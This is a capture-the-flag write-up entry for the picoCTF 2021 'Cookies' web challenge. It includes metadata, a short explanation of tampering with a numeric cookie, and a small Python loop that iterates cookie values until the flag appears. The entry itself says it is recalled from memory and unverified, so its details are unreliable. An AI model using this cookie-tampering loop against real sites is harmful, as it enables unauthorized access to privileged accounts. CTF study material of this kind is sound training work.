---
challenge: "Cookies"
ctf: "picoCTF 2021"
year: 2021
category: web
difficulty: easy
points: 80
techniques: [client-side-auth-bypass]
tools: [browser, "devtools", curl]
tags: [web, cookies, parameter-tampering]
source_url: "https://play.picoctf.org/practice"
license: "unknown"
scrape_date: "2026-12-09"
has_runnable_env: true
flag_format: "picoCTF{...}"
verified: false
status: seed
train_ok: true
---

> [!warning] Unverified (hand-converted from recall)
> Recalled from memory to seed the schema, not re-checked against the source. The flag, exact points, year, source URL, and license may be wrong. Verify before relying on this entry.

## Challenge description

A site sets a `name` cookie to an index (e.g. `-1` or `0`). Incrementing the
cookie through the allowed range eventually reaches an "admin" value that prints
the flag.

## Recon

After submitting a known name, the response sets a numeric `name` cookie. The
page content changes with the cookie value.

## Key idea

Server trusts a client-held cookie as an index. Tamper it to reach the
privileged value. See [[client-side-auth-bypass]].

## Solution steps

1. Observe the `name` cookie value.
2. Iterate it (0,1,2,...) and reload until the flag page appears.

## Solve script

```python
import requests
for i in range(0, 30):
    r = requests.get(URL, cookies={"name": str(i)})
    if "picoCTF{" in r.text:
        print(i, r.text); break
```

## Flag

```
picoCTF{...}   # (unverified)
```

## Source

- Source: picoCTF practice
